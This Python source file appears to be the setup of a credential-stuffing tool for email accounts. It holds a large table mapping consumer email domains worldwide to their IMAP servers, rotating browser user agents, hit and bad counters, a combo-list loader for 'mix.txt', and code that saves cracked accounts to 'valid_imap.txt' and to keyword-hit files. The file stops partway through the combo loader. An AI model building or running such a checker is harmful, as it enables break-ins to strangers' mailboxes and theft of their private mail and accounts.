import imaplib
import ssl
import requests
import uuid
import random
import sys, os
from colorama import Fore, Style, init
import threading
from datetime import datetime
import concurrent.futures
from tkinter import filedialog, Tk
from pathlib import Path

init(autoreset=True)


def _grp(host: str, *domains: str, port: int = 993, mode: str = "ssl") -> dict:
    return {d: (host, port, mode) for d in domains}


IMAP_DOMAINS: dict[str, tuple[str, int, str]] = {}

IMAP_DOMAINS.update({
    **_grp("imap.gmail.com", "gmail.com", "googlemail.com"),
})

_MS = "outlook.office365.com"
IMAP_DOMAINS.update({
    **_grp(_MS,
        "outlook.com", "outlook.co.uk", "outlook.de", "outlook.fr", "outlook.it",
        "outlook.es", "outlook.nl", "outlook.be", "outlook.at", "outlook.ch",
        "outlook.dk", "outlook.se", "outlook.no", "outlook.fi", "outlook.ie",
        "outlook.pt", "outlook.gr", "outlook.pl", "outlook.cz", "outlook.ro",
        "outlook.hu", "outlook.bg", "outlook.co.jp", "outlook.jp", "outlook.kr",
        "outlook.com.au", "outlook.co.nz", "outlook.co.in", "outlook.com.sg",
        "outlook.com.my", "outlook.co.id", "outlook.ph", "outlook.com.vn",
        "outlook.com.hk", "outlook.com.tw", "outlook.com.br", "outlook.com.mx",
        "outlook.com.ar", "outlook.com.tr", "outlook.com.sa", "outlook.ae",
    ),
    **_grp(_MS,
        "hotmail.com", "hotmail.co.uk", "hotmail.de", "hotmail.fr", "hotmail.it",
        "hotmail.es", "hotmail.nl", "hotmail.be", "hotmail.at", "hotmail.ch",
        "hotmail.dk", "hotmail.se", "hotmail.no", "hotmail.fi", "hotmail.ie",
        "hotmail.pt", "hotmail.gr", "hotmail.pl", "hotmail.cz", "hotmail.ro",
        "hotmail.co.jp", "hotmail.com.au", "hotmail.co.nz", "hotmail.co.in",
        "hotmail.com.br", "hotmail.com.mx", "hotmail.com.ar", "hotmail.com.tr",
        "hotmail.com.sa", "hotmail.ae",
    ),
    **_grp(_MS,
        "live.com", "live.co.uk", "live.de", "live.fr", "live.it", "live.es",
        "live.nl", "live.be", "live.at", "live.ch", "live.dk", "live.se",
        "live.no", "live.fi", "live.ie", "live.pt", "live.pl", "live.cz",
        "live.ro", "live.co.jp", "live.jp", "live.kr", "live.com.au",
        "live.co.nz", "live.co.in", "live.com.sg", "live.com.my", "live.co.id",
        "live.ph", "live.com.vn", "live.com.hk", "live.com.tw", "live.com.br",
        "live.com.mx", "live.com.ar", "live.com.tr", "live.com.sa", "msn.com",
    ),
})

_YH = "imap.mail.yahoo.com"
IMAP_DOMAINS.update({
    **_grp(_YH,
        "yahoo.com", "yahoo.co.uk", "yahoo.de", "yahoo.fr", "yahoo.it",
        "yahoo.es", "yahoo.nl", "yahoo.be", "yahoo.at", "yahoo.ch",
        "yahoo.dk", "yahoo.se", "yahoo.no", "yahoo.fi", "yahoo.ie",
        "yahoo.pt", "yahoo.gr", "yahoo.ro", "yahoo.pl", "yahoo.cz",
        "yahoo.hu", "yahoo.bg", "yahoo.co.jp", "yahoo.co.kr",
        "yahoo.com.au", "yahoo.co.nz", "yahoo.co.in", "yahoo.com.sg",
        "yahoo.com.my", "yahoo.co.id", "yahoo.com.ph", "yahoo.com.vn",
        "yahoo.com.hk", "yahoo.com.tw", "yahoo.com.br", "yahoo.com.mx",
        "yahoo.com.ar", "yahoo.com.co", "yahoo.com.pe", "yahoo.com.tr",
        "yahoo.com.sa", "yahoo.ae", "yahoo.com.ng", "yahoo.co.za",
        "yahoo.co.il", "ymail.com", "rocketmail.com",
    ),
})

IMAP_DOMAINS.update({
    **_grp("imap.aol.com",
        "aol.com", "aol.co.uk", "aol.de", "aol.fr", "aol.it",
        "aol.es", "aol.jp", "aol.ca", "aim.com",
    ),
})

IMAP_DOMAINS.update({
    **_grp("imap.mail.me.com", "icloud.com", "me.com", "mac.com"),
})

IMAP_DOMAINS.update({
    **_grp("imap.yandex.com",
        "yandex.com", "yandex.ru", "yandex.by", "yandex.kz",
        "yandex.ua", "ya.ru", "yandex.com.tr",
    ),
})

IMAP_DOMAINS.update({
    **_grp("imap.mail.ru",
        "mail.ru", "inbox.ru", "bk.ru", "list.ru", "internet.ru",
    ),
})

IMAP_DOMAINS.update({
    **_grp("imap.zoho.com",    "zoho.com", "zohomail.com"),
    **_grp("imap.zoho.in",     "zoho.in"),
    **_grp("imap.zoho.eu",     "zoho.eu"),
    **_grp("imap.zoho.com.au", "zoho.com.au"),
    **_grp("imap.zoho.jp",     "zoho.jp"),
})

IMAP_DOMAINS.update({
    **_grp("imap.gmx.com", "gmx.com", "gmx.co.uk", "gmx.fr", "gmx.es", "gmx.us"),
    **_grp("imap.gmx.net", "gmx.net", "gmx.de", "gmx.at", "gmx.ch"),
})

IMAP_DOMAINS.update({
    "web.de":       ("imap.web.de", 993, "ssl"),
    "freenet.de":   ("imap.freenet.de", 993, "ssl"),
    "t-online.de":  ("secureimap.t-online.de", 993, "ssl"),
    "1und1.de":     ("imap.1und1.de", 993, "ssl"),
    "online.de":    ("imap.1und1.de", 993, "ssl"),
    "arcor.de":     ("imap.arcor.de", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "posteo.de":      ("posteo.de", 993, "ssl"),
    "posteo.net":     ("posteo.de", 993, "ssl"),
    "mailbox.org":    ("imap.mailbox.org", 993, "ssl"),
    "hushmail.com":   ("imap.hushmail.com", 993, "ssl"),
    "hush.com":       ("imap.hushmail.com", 993, "ssl"),
    "hushmail.me":    ("imap.hushmail.com", 993, "ssl"),
    "runbox.com":     ("imap.runbox.com", 993, "ssl"),
})

IMAP_DOMAINS.update({
    **_grp("imap.fastmail.com",
        "fastmail.com", "fastmail.fm", "fastmail.us", "fastmail.co.uk",
    ),
})

IMAP_DOMAINS.update({
    "tutanota.com": ("imap.tutanota.com", 993, "ssl"),
    "tuta.io":      ("imap.tutanota.com", 993, "ssl"),
    "tuta.com":     ("imap.tutanota.com", 993, "ssl"),
})

IMAP_DOMAINS.update({
    **_grp("imap.mail.com",
        "mail.com", "email.com", "usa.com", "post.com", "europe.com",
        "dr.com", "consultant.com", "engineer.com", "doctor.com",
        "lawyer.com", "musician.org", "programmer.net", "teacher.com",
        "accountant.com", "scientist.com", "executive.com", "techie.com",
        "linuxmail.org", "iname.com", "mymail.com",
    ),
})

IMAP_DOMAINS.update({
    **_grp("mail.btinternet.com", "btinternet.com", "btopenworld.com"),
    "virginmedia.com":   ("imap.virginmedia.com", 993, "ssl"),
    "ntlworld.com":      ("imap.ntlworld.com", 993, "ssl"),
    "sky.com":           ("imap.tools.sky.com", 993, "ssl"),
    "talktalk.net":      ("imap.talktalk.net", 993, "ssl"),
    **_grp("imap.tiscali.co.uk", "tiscali.co.uk", "lineone.net"),
    "plus.net":          ("imap.plus.net", 993, "ssl"),
    "waitrose.com":      ("imap.waitrose.com", 993, "ssl"),
    "tesco.net":         ("imap.tesco.net", 993, "ssl"),
    **_grp("imap.orange.net", "orange.net", "orangehome.co.uk"),
    "freeserve.co.uk":   ("imap.freeserve.co.uk", 993, "ssl"),
    "supanet.com":       ("imap.supanet.com", 993, "ssl"),
    "ukonline.co.uk":    ("imap.ukonline.co.uk", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "comcast.net":       ("imap.comcast.net", 993, "ssl"),
    "verizon.net":       ("imap.verizon.net", 993, "ssl"),
    **_grp("imap.mail.att.net",
        "att.net", "sbcglobal.net", "pacbell.net", "bellsouth.net",
        "ameritech.net", "prodigy.net", "flash.net", "nvbell.net",
        "swbell.net", "wans.net",
    ),
    "cox.net":           ("imap.cox.net", 993, "ssl"),
    "charter.net":       ("mobile.charter.net", 993, "ssl"),
    **_grp("imap.rr.com",
        "roadrunner.com", "rr.com", "twc.com", "brighthouse.com", "hawaii.rr.com",
    ),
    "earthlink.net":     ("imap.earthlink.net", 993, "ssl"),
    "windstream.net":    ("imap.windstream.net", 993, "ssl"),
    **_grp("imap.frontier.com", "frontier.com", "frontiernet.net"),
    "centurylink.net":   ("imap.centurylink.net", 993, "ssl"),
    "q.com":             ("imap.q.com", 993, "ssl"),
    "suddenlink.net":    ("imap.suddenlink.net", 993, "ssl"),
    "wowway.com":        ("imap.wowway.com", 993, "ssl"),
    "mediacomcc.com":    ("imap.mediacomcc.com", 993, "ssl"),
    "optimum.net":       ("imap.optimum.net", 993, "ssl"),
    "rcn.com":           ("imap.rcn.com", 993, "ssl"),
    **_grp("imap.netzero.com", "netzero.net", "netzero.com", "bluelight.com"),
    "juno.com":          ("imap.juno.com", 993, "ssl"),
})

IMAP_DOMAINS.update({
    **_grp("imap.wanadoo.fr", "wanadoo.fr"),
    **_grp("imap.orange.fr",  "orange.fr"),
    "free.fr":           ("imap.free.fr", 993, "ssl"),
    "sfr.fr":            ("imap.sfr.fr", 993, "ssl"),
    "neuf.fr":           ("imap.neuf.fr", 993, "ssl"),
    "numericable.fr":    ("imap.numericable.fr", 993, "ssl"),
    "bbox.fr":           ("imap.bbox.fr", 993, "ssl"),
    "laposte.net":       ("imap.laposte.net", 993, "ssl"),
    "club-internet.fr":  ("imap.club-internet.fr", 993, "ssl"),
    "aliceadsl.fr":      ("imap.aliceadsl.fr", 993, "ssl"),
    "9online.fr":        ("imap.9online.fr", 993, "ssl"),
    "cegetel.net":       ("imap.cegetel.net", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "tiscali.it":        ("imap.tiscali.it", 993, "ssl"),
    "libero.it":         ("imap.libero.it", 993, "ssl"),
    "virgilio.it":       ("imap.virgilio.it", 993, "ssl"),
    "tin.it":            ("imap.tin.it", 993, "ssl"),
    "alice.it":          ("imap.alice.it", 993, "ssl"),
    "fastwebnet.it":     ("imap.fastwebnet.it", 993, "ssl"),
    "telecomitalia.it":  ("imap.telecomitalia.it", 993, "ssl"),
    "inwind.it":         ("imap.inwind.it", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "wanadoo.es":        ("imap.wanadoo.es", 993, "ssl"),
    "telefonica.net":    ("imap.telefonica.net", 993, "ssl"),
    "terra.es":          ("imap.terra.es", 993, "ssl"),
    "ya.com":            ("imap.ya.com", 993, "ssl"),
    "ono.com":           ("imap.ono.com", 993, "ssl"),
    "movistar.es":       ("imap.movistar.es", 993, "ssl"),
    "euskaltel.net":     ("imap.euskaltel.net", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "xs4all.nl":         ("imap.xs4all.nl", 993, "ssl"),
    "ziggo.nl":          ("imap.ziggo.nl", 993, "ssl"),
    "kpnmail.nl":        ("imap.kpnmail.nl", 993, "ssl"),
    "hetnet.nl":         ("imap.hetnet.nl", 993, "ssl"),
    "planet.nl":         ("imap.planet.nl", 993, "ssl"),
    "online.nl":         ("imap.online.nl", 993, "ssl"),
    "home.nl":           ("imap.home.nl", 993, "ssl"),
    "upcmail.nl":        ("imap.upcmail.nl", 993, "ssl"),
})

IMAP_DOMAINS.update({
    **_grp("imap.telia.com", "telia.com"),
    **_grp("imap.telia.se",  "telia.se"),
    **_grp("imap.telia.dk",  "telia.dk"),
    "telenor.no":        ("imap.telenor.no", 993, "ssl"),
    "telenor.se":        ("imap.telenor.se", 993, "ssl"),
    "online.no":         ("imap.online.no", 993, "ssl"),
    "c2i.net":           ("imap.c2i.net", 993, "ssl"),
    "bredband.net":      ("imap.bredband.net", 993, "ssl"),
    "comhem.se":         ("imap.comhem.se", 993, "ssl"),
    "bahnhof.se":        ("imap.bahnhof.se", 993, "ssl"),
    "spray.se":          ("imap.spray.se", 993, "ssl"),
    "passagen.se":       ("imap.passagen.se", 993, "ssl"),
    "tele2.se":          ("imap.tele2.se", 993, "ssl"),
    "tele2.no":          ("imap.tele2.no", 993, "ssl"),
    "tele2.com":         ("imap.tele2.com", 993, "ssl"),
    "elisa.fi":          ("imap.elisa.fi", 993, "ssl"),
    "saunalahti.fi":     ("imap.saunalahti.fi", 993, "ssl"),
    "luukku.com":        ("imap.luukku.com", 993, "ssl"),
    "suomi24.fi":        ("imap.suomi24.fi", 993, "ssl"),
    "kolumbus.fi":       ("imap.kolumbus.fi", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "seznam.cz":         ("imap.seznam.cz", 993, "ssl"),
    "centrum.cz":        ("imap.centrum.cz", 993, "ssl"),
    "email.cz":          ("imap.email.cz", 993, "ssl"),
    "volny.cz":          ("imap.volny.cz", 993, "ssl"),
    "atlas.cz":          ("imap.atlas.cz", 993, "ssl"),
    "azet.sk":           ("imap.azet.sk", 993, "ssl"),
    "zoznam.sk":         ("imap.zoznam.sk", 993, "ssl"),
    "post.sk":           ("imap.post.sk", 993, "ssl"),
    "wp.pl":             ("imap.wp.pl", 993, "ssl"),
    "onet.pl":           ("imap.onet.pl", 993, "ssl"),
    "o2.pl":             ("imap.o2.pl", 993, "ssl"),
    "interia.pl":        ("imap.interia.pl", 993, "ssl"),
    "gazeta.pl":         ("imap.gazeta.pl", 993, "ssl"),
    "tlen.pl":           ("imap.tlen.pl", 993, "ssl"),
    "poczta.onet.pl":    ("imap.poczta.onet.pl", 993, "ssl"),
    "rambler.ru":        ("imap.rambler.ru", 993, "ssl"),
    "ukr.net":           ("imap.ukr.net", 993, "ssl"),
    "i.ua":              ("imap.i.ua", 993, "ssl"),
    "meta.ua":           ("imap.meta.ua", 993, "ssl"),
    "mail.bg":           ("imap.mail.bg", 993, "ssl"),
    "abv.bg":            ("imap.abv.bg", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "naver.com":         ("imap.naver.com", 993, "ssl"),
    "hanmail.net":       ("imap.hanmail.net", 993, "ssl"),
    "daum.net":          ("imap.daum.net", 993, "ssl"),
    "nate.com":          ("imap.nate.com", 993, "ssl"),
    "korea.com":         ("imap.korea.com", 993, "ssl"),
    "chollian.net":      ("imap.chollian.net", 993, "ssl"),
    "dreamwiz.com":      ("imap.dreamwiz.com", 993, "ssl"),
    "kornet.net":        ("imap.kornet.net", 993, "ssl"),
    "paran.com":         ("imap.paran.com", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "nifty.com":         ("imap.nifty.com", 993, "ssl"),
    "biglobe.ne.jp":     ("imap.biglobe.ne.jp", 993, "ssl"),
    "so-net.ne.jp":      ("imap.so-net.ne.jp", 993, "ssl"),
    "ocn.ne.jp":         ("imap.ocn.ne.jp", 993, "ssl"),
    "plala.or.jp":       ("imap.plala.or.jp", 993, "ssl"),
    "infoseek.jp":       ("imap.infoseek.jp", 993, "ssl"),
    "goo.jp":            ("imap.goo.jp", 993, "ssl"),
    "excite.co.jp":      ("imap.excite.co.jp", 993, "ssl"),
    "ybb.ne.jp":         ("imap.ybb.ne.jp", 993, "ssl"),
    "mopera.net":        ("imap.mopera.net", 993, "ssl"),
    "docomo.ne.jp":      ("imap.spmode.ne.jp", 993, "ssl"),
    "ezweb.ne.jp":       ("imap.au.com", 993, "ssl"),
    "softbank.ne.jp":    ("imap.softbank.ne.jp", 993, "ssl"),
})

IMAP_DOMAINS.update({
    **_grp("imap.qq.com", "qq.com", "foxmail.com"),
    "163.com":           ("imap.163.com", 993, "ssl"),
    "126.com":           ("imap.126.com", 993, "ssl"),
    "yeah.net":          ("imap.yeah.net", 993, "ssl"),
    "188.com":           ("imap.188.com", 993, "ssl"),
    "21cn.com":          ("imap.21cn.com", 993, "ssl"),
    "sina.com":          ("imap.sina.com", 993, "ssl"),
    "sina.cn":           ("imap.sina.cn", 993, "ssl"),
    "sohu.com":          ("imap.sohu.com", 993, "ssl"),
    "139.com":           ("imap.139.com", 993, "ssl"),
    "wo.cn":             ("imap.wo.cn", 993, "ssl"),
    "189.cn":            ("imap.189.cn", 993, "ssl"),
    "aliyun.com":        ("imap.aliyun.com", 993, "ssl"),
    "tom.com":           ("imap.tom.com", 993, "ssl"),
    "263.net":           ("imap.263.net", 993, "ssl"),
    "china.com":         ("imap.china.com", 993, "ssl"),
    "netease.com":       ("imap.163.com", 993, "ssl"),
    "vip.163.com":       ("imap.vip.163.com", 993, "ssl"),
    "vip.126.com":       ("imap.vip.126.com", 993, "ssl"),
    "vip.sina.com":      ("imap.vip.sina.com", 993, "ssl"),
})

IMAP_DOMAINS.update({
    **_grp("imap.rediffmail.com", "rediffmail.com", "rediff.com"),
    "sify.com":          ("imap.sify.com", 993, "ssl"),
    "indiatimes.com":    ("imap.indiatimes.com", 993, "ssl"),
    "in.com":            ("imap.in.com", 993, "ssl"),
    "airtelmail.in":     ("imap.airtelmail.in", 993, "ssl"),
    "mtnl.net.in":       ("imap.mtnl.net.in", 993, "ssl"),
    "vsnl.net":          ("imap.vsnl.net", 993, "ssl"),
    "vsnl.com":          ("imap.vsnl.com", 993, "ssl"),
    "bsnl.in":           ("imap.bsnl.in", 993, "ssl"),
    "dataone.in":        ("imap.dataone.in", 993, "ssl"),
    "tataindicom.com":   ("imap.tataindicom.com", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "uol.com.br":        ("imap.uol.com.br", 993, "ssl"),
    "bol.com.br":        ("imap.bol.com.br", 993, "ssl"),
    "terra.com.br":      ("imap.terra.com.br", 993, "ssl"),
    "ig.com.br":         ("imap.ig.com.br", 993, "ssl"),
    **_grp("imap.globo.com", "globo.com", "globo.com.br"),
    "r7.com":            ("imap.r7.com", 993, "ssl"),
    "zipmail.com.br":    ("imap.zipmail.com.br", 993, "ssl"),
    "terra.com.mx":      ("imap.terra.com.mx", 993, "ssl"),
    "fibertel.com.ar":   ("imap.fibertel.com.ar", 993, "ssl"),
    "speedy.com.ar":     ("imap.speedy.com.ar", 993, "ssl"),
    "ciudad.com.ar":     ("imap.ciudad.com.ar", 993, "ssl"),
    "arnet.com.ar":      ("imap.arnet.com.ar", 993, "ssl"),
    "prodigy.net.mx":    ("imap.prodigy.net.mx", 993, "ssl"),
    "telcel.com":        ("imap.telcel.com", 993, "ssl"),
    "vtr.net":           ("imap.vtr.net", 993, "ssl"),
    "entelmail.cl":      ("imap.entelmail.cl", 993, "ssl"),
    "etb.net.co":        ("imap.etb.net.co", 993, "ssl"),
    "cantv.net":         ("imap.cantv.net", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "maktoob.com":       ("imap.maktoob.com", 993, "ssl"),
    "batelco.com.bh":    ("imap.batelco.com.bh", 993, "ssl"),
    "sahilonline.net":   ("imap.sahilonline.net", 993, "ssl"),
    "sananet.net":       ("imap.sananet.net", 993, "ssl"),
    "walla.co.il":       ("imap.walla.co.il", 993, "ssl"),
    "walla.com":         ("imap.walla.com", 993, "ssl"),
    "bezeqint.net":      ("imap.bezeqint.net", 993, "ssl"),
    "netvision.net.il":  ("imap.netvision.net.il", 993, "ssl"),
    "012.net.il":        ("imap.012.net.il", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "bigpond.com":       ("imap.bigpond.com", 993, "ssl"),
    "optusnet.com.au":   ("imap.optusnet.com.au", 993, "ssl"),
    "iinet.net.au":      ("imap.iinet.net.au", 993, "ssl"),
    "westnet.com.au":    ("imap.westnet.com.au", 993, "ssl"),
    "tpg.com.au":        ("imap.tpg.com.au", 993, "ssl"),
    "internode.on.net":  ("imap.internode.on.net", 993, "ssl"),
    "dodo.com.au":       ("imap.dodo.com.au", 993, "ssl"),
    "iprimus.com.au":    ("imap.iprimus.com.au", 993, "ssl"),
    "ozemail.com.au":    ("imap.ozemail.com.au", 993, "ssl"),
    "xtra.co.nz":        ("imap.xtra.co.nz", 993, "ssl"),
    "vodafone.co.nz":    ("imap.vodafone.co.nz", 993, "ssl"),
    "slingshot.co.nz":   ("imap.slingshot.co.nz", 993, "ssl"),
    "orcon.net.nz":      ("imap.orcon.net.nz", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "sympatico.ca":      ("imap.sympatico.ca", 993, "ssl"),
    "bell.net":          ("imap.bell.net", 993, "ssl"),
    "bell.ca":           ("imap.bell.ca", 993, "ssl"),
    "shaw.ca":           ("imap.shaw.ca", 993, "ssl"),
    "rogers.com":        ("imap.rogers.com", 993, "ssl"),
    "videotron.ca":      ("imap.videotron.ca", 993, "ssl"),
    "cogeco.ca":         ("imap.cogeco.ca", 993, "ssl"),
    "telus.net":         ("imap.telus.net", 993, "ssl"),
    "eastlink.ca":       ("imap.eastlink.ca", 993, "ssl"),
    "accesscomm.ca":     ("imap.accesscomm.ca", 993, "ssl"),
    "mts.net":           ("imap.mts.net", 993, "ssl"),
    "sasktel.net":       ("imap.sasktel.net", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "telkomsa.net":      ("imap.telkomsa.net", 993, "ssl"),
    "mweb.co.za":        ("imap.mweb.co.za", 993, "ssl"),
    "webmail.co.za":     ("imap.webmail.co.za", 993, "ssl"),
    "vodamail.co.za":    ("imap.vodamail.co.za", 993, "ssl"),
    "mtnloaded.co.za":   ("imap.mtnloaded.co.za", 993, "ssl"),
    "cytanet.com.cy":    ("imap.cytanet.com.cy", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "lycos.com":         ("imap.lycos.com", 993, "ssl"),
    "lycos.co.uk":       ("imap.lycos.co.uk", 993, "ssl"),
    "lycos.de":          ("imap.lycos.de", 993, "ssl"),
    "lycos.fr":          ("imap.lycos.fr", 993, "ssl"),
    "lycos.it":          ("imap.lycos.it", 993, "ssl"),
    "lycos.es":          ("imap.lycos.es", 993, "ssl"),
    "lycosmail.com":     ("imap.lycos.com", 993, "ssl"),
    "excite.com":        ("imap.excite.com", 993, "ssl"),
    "excite.co.uk":      ("imap.excite.co.uk", 993, "ssl"),
    "excite.it":         ("imap.excite.it", 993, "ssl"),
    "excite.de":         ("imap.excite.de", 993, "ssl"),
    "excite.fr":         ("imap.excite.fr", 993, "ssl"),
})

IMAP_DOMAINS.update({
    "inbox.com":         ("imap.inbox.com", 993, "ssl"),
    "mailinator.com":    ("imap.mailinator.com", 993, "ssl"),
    "yopmail.com":       ("imap.yopmail.com", 993, "ssl"),
    "privaterelay.appleid.com": ("imap.mail.me.com", 993, "ssl"),
    "tweakmail.com":     ("imap.tweakmail.com", 993, "ssl"),
    "duck.com":          ("imap.mail.me.com", 993, "ssl"),
    "duckduckgo.com":    ("imap.mail.me.com", 993, "ssl"),
})

_BULK_MISC = {
    "webmail.co.uk": "imap.webmail.co.uk",
    "mailbox.co.uk": "imap.mailbox.co.uk",
    "email.co.uk": "imap.email.co.uk",
    "inbox.co.uk": "imap.inbox.co.uk",
    "mail.de": "imap.mail.de",
    "mail.at": "imap.mail.at",
    "mail.ch": "imap.mail.ch",
    "mail.li": "imap.mail.li",
    "mail.lu": "imap.mail.lu",
    "email.de": "imap.email.de",
    "email.fr": "imap.email.fr",
    "email.it": "imap.email.it",
    "email.es": "imap.email.es",
    "email.pt": "imap.email.pt",
    "email.gr": "imap.email.gr",
    "email.nl": "imap.email.nl",
    "email.be": "imap.email.be",
    "email.at": "imap.email.at",
    "email.ch": "imap.email.ch",
    "email.dk": "imap.email.dk",
    "email.se": "imap.email.se",
    "email.no": "imap.email.no",
    "email.fi": "imap.email.fi",
    "email.ie": "imap.email.ie",
    "email.pl": "imap.email.pl",
    "email.cz": "imap.email.cz",
    "email.sk": "imap.email.sk",
    "email.hu": "imap.email.hu",
    "email.ro": "imap.email.ro",
    "email.bg": "imap.email.bg",
    "email.hr": "imap.email.hr",
    "email.si": "imap.email.si",
    "email.rs": "imap.email.rs",
    "email.ba": "imap.email.ba",
    "email.mk": "imap.email.mk",
    "email.al": "imap.email.al",
    "email.me": "imap.email.me",
    "email.ee": "imap.email.ee",
    "email.lv": "imap.email.lv",
    "email.lt": "imap.email.lt",
    "email.ua": "imap.email.ua",
    "email.by": "imap.email.by",
    "email.ru": "imap.email.ru",
    "email.kz": "imap.email.kz",
    "email.uz": "imap.email.uz",
    "email.kg": "imap.email.kg",
    "email.tj": "imap.email.tj",
    "email.tm": "imap.email.tm",
    "email.az": "imap.email.az",
    "email.am": "imap.email.am",
    "email.ge": "imap.email.ge",
    "email.md": "imap.email.md",
    "email.tr": "imap.email.tr",
    "email.sg": "imap.email.sg",
    "email.my": "imap.email.my",
    "email.id": "imap.email.id",
    "email.ph": "imap.email.ph",
    "email.th": "imap.email.th",
    "email.vn": "imap.email.vn",
    "email.kh": "imap.email.kh",
    "email.la": "imap.email.la",
    "email.mm": "imap.email.mm",
    "email.bn": "imap.email.bn",
    "email.hk": "imap.email.hk",
    "email.tw": "imap.email.tw",
    "email.kr": "imap.email.kr",
    "email.jp": "imap.email.jp",
    "email.cn": "imap.email.cn",
    "email.in": "imap.email.in",
    "email.pk": "imap.email.pk",
    "email.bd": "imap.email.bd",
    "email.lk": "imap.email.lk",
    "email.np": "imap.email.np",
    "email.bt": "imap.email.bt",
    "email.mv": "imap.email.mv",
    "email.af": "imap.email.af",
    "email.au": "imap.email.au",
    "email.nz": "imap.email.nz",
    "email.fj": "imap.email.fj",
    "email.pg": "imap.email.pg",
    "email.ws": "imap.email.ws",
    "email.to": "imap.email.to",
    "email.za": "imap.email.za",
    "email.ng": "imap.email.ng",
    "email.ke": "imap.email.ke",
    "email.gh": "imap.email.gh",
    "email.eg": "imap.email.eg",
    "email.ma": "imap.email.ma",
    "email.dz": "imap.email.dz",
    "email.tn": "imap.email.tn",
    "email.ly": "imap.email.ly",
    "email.sd": "imap.email.sd",
    "email.et": "imap.email.et",
    "email.tz": "imap.email.tz",
    "email.ug": "imap.email.ug",
    "email.rw": "imap.email.rw",
    "email.sn": "imap.email.sn",
    "email.ci": "imap.email.ci",
    "email.cm": "imap.email.cm",
    "email.zw": "imap.email.zw",
    "email.zm": "imap.email.zm",
    "email.mz": "imap.email.mz",
    "email.ao": "imap.email.ao",
    "email.bw": "imap.email.bw",
    "email.na": "imap.email.na",
    "email.mu": "imap.email.mu",
    "email.mg": "imap.email.mg",
    "email.br": "imap.email.br",
    "email.ar": "imap.email.ar",
    "email.cl": "imap.email.cl",
    "email.co": "imap.email.co",
    "email.pe": "imap.email.pe",
    "email.ve": "imap.email.ve",
    "email.ec": "imap.email.ec",
    "email.uy": "imap.email.uy",
    "email.py": "imap.email.py",
    "email.bo": "imap.email.bo",
    "email.mx": "imap.email.mx",
    "email.gt": "imap.email.gt",
    "email.hn": "imap.email.hn",
    "email.sv": "imap.email.sv",
    "email.ni": "imap.email.ni",
    "email.cr": "imap.email.cr",
    "email.pa": "imap.email.pa",
    "email.do": "imap.email.do",
    "email.cu": "imap.email.cu",
    "email.ht": "imap.email.ht",
    "email.jm": "imap.email.jm",
    "email.tt": "imap.email.tt",
    "email.bs": "imap.email.bs",
    "email.bb": "imap.email.bb",
    "email.sa": "imap.email.sa",
    "email.ae": "imap.email.ae",
    "email.qa": "imap.email.qa",
    "email.kw": "imap.email.kw",
    "email.bh": "imap.email.bh",
    "email.om": "imap.email.om",
    "email.jo": "imap.email.jo",
    "email.lb": "imap.email.lb",
    "email.sy": "imap.email.sy",
    "email.iq": "imap.email.iq",
    "email.ir": "imap.email.ir",
    "email.il": "imap.email.il",
    "email.ps": "imap.email.ps",
    "email.ye": "imap.email.ye",
}
for _domain, _host in _BULK_MISC.items():
    if _domain not in IMAP_DOMAINS:
        IMAP_DOMAINS[_domain] = (_host, 993, "ssl")


def generate_user_agent():
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPad; CPU OS 15_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
    ]
    return random.choice(user_agents)

now = datetime.now()
Data = now.strftime("%Y-%m-%d %H-%M-%S")
ResultFOLDER = f"Result/result-{Data}"
os.makedirs(ResultFOLDER, exist_ok=True)

KeywordsFOLDER = os.path.join(ResultFOLDER, "Keywords")
os.makedirs(KeywordsFOLDER, exist_ok=True)

lock = threading.Lock()
hit = 0
custom = 0
bad = 0
totalAccount = 0
processed = 0

def print_banner():
    banner = f"""
{Fore.CYAN}
                 ____  ___
   __ _____  ___/ / / <  /
  / // / _ \/ _  / _ \/ /  
  \_,_/ .__/\_,_/_//_/_/  
     /_/                  
    a d m i n ~ @ u p d h 1
{Style.RESET_ALL}
    """
    print(banner)

def saveResult(acc, status, keyword_results=None, total_msgs=0):
    global ResultFOLDER, KeywordsFOLDER
    
    validFile = os.path.join(ResultFOLDER, "valid_imap.txt")
    
    with open(validFile, "a", encoding='utf-8') as f:
        f.write(f"{acc}\n")
    
    if status == "HIT" and keyword_results:
        for kw, count in keyword_results.items():
            safe_keyword = kw.replace(" ", "_").replace(",", "_")
            keyword_file = os.path.join(KeywordsFOLDER, f"{safe_keyword}.txt")
            with open(keyword_file, "a", encoding='utf-8') as f:
                f.write(f"{acc} | [{kw}: {count}] | Total msg: {total_msgs}\n")

def select_combo_file():
     file_path = "mix.txt"
     if not os.path.exists(file_path):
         print(f"{Fore.RED}[!] Error: '{file_path}' not found! Please create the file.{Style.RESET_ALL}")
         return None
